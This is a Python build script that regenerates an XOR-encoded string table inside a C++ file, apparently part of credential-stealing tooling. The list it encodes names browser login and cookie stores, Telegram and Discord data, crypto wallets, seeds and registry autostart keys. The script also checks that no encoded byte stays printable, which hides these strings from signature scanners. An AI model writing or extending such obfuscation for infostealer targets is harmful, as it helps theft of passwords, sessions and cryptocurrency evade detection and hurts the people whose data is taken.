"""Regenerates the XOR-encoded credential marker table inside vtmorph.cpp."""

import re
import sys

MARKERS = [
    "appdata", "roaming", "local storage", "login data", "web data",
    "leveldb", "cookies", "logins.json", "key3.db", "key4.db", "places.sqlite",
    "tdata", "telegram", "discord", "chrome", "chromium", "firefox", "brave",
    "opera", "vivaldi", "edge" + chr(92), "mozilla", "wallet", "exodus",
    "electrum", "metamask", "coinbase", "binance", "keystore", "seed", "vault",
    "passwords", "credentials", "autofill",
    "software" + chr(92), "currentversion", "currentcontrolset", "hkey",
    chr(92) + "microsoft" + chr(92), chr(92) + "windows" + chr(92),
    "run" + chr(92), "runonce",
]

KEY = 0x80


def build_blob() -> list[int]:
    blob: list[int] = []
    for marker in MARKERS:
        for ch in marker:
            encoded = ord(ch) ^ KEY
            assert 0x80 <= encoded <= 0xFF, f"marker {marker!r} leaks a printable byte"
            blob.append(encoded)
        blob.append(0x00)
    blob.append(0x00)
    return blob


def render(blob: list[int]) -> str:
    rows = []
    for index in range(0, len(blob), 12):
        chunk = ", ".join(f"0x{byte:02x}" for byte in blob[index:index + 12])
        rows.append(f"    {chunk},")
    return "\n".join(rows)


def main() -> int:
    path = "vtmorph.cpp"
    source = open(path, encoding="utf-8").read()

    start = source.find("const unsigned char kMarkerBlob[] = {")
    if start < 0:
        print("marker blob not found", file=sys.stderr)
        return 1
    end = source.find("};", start) + 2

    blob = build_blob()
    block = (
        "const unsigned char kMarkerBlob[] = {\n"
        + render(blob)
        + "\n};"
    )

    source = source[:start] + block + source[end:]
    open(path, "w", encoding="utf-8", newline="").write(source)
    print(f"markers {len(MARKERS)}  bytes {len(blob)}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
